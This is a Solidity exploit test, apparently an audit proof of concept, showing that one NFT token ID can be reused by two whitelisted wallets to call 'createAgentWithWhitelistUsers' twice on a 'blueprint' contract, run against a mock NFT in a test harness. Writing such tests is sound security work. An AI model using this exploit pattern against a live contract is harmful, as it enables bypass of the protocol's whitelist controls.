// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_594_L04_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker1 = address(0xB0B1);
    address attacker2 = address(0xB0B2);
    uint256 constant TOKEN_ID = 1;
    bytes32 constant P1 = bytes32(uint256(1));
    bytes32 constant P2 = bytes32(uint256(2));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _attacker(attacker1);
        _attacker(attacker2);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker1);
        blueprint.addWhitelistAddress(attacker2);
        nft.mint(attacker1, TOKEN_ID);

        vm.prank(attacker1);
        blueprint.createAgentWithWhitelistUsers(P1, "proposal", address(0), "url", TOKEN_ID);

        // Simulate transferring the NFT to the second whitelisted wallet.
        nft.mint(attacker2, TOKEN_ID);

        vm.prank(attacker2);
        bool ok;
        try blueprint.createAgentWithWhitelistUsers(P2, "proposal2", address(0), "url2", TOKEN_ID) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "whitelist tokenId reuse failed");
    }
}
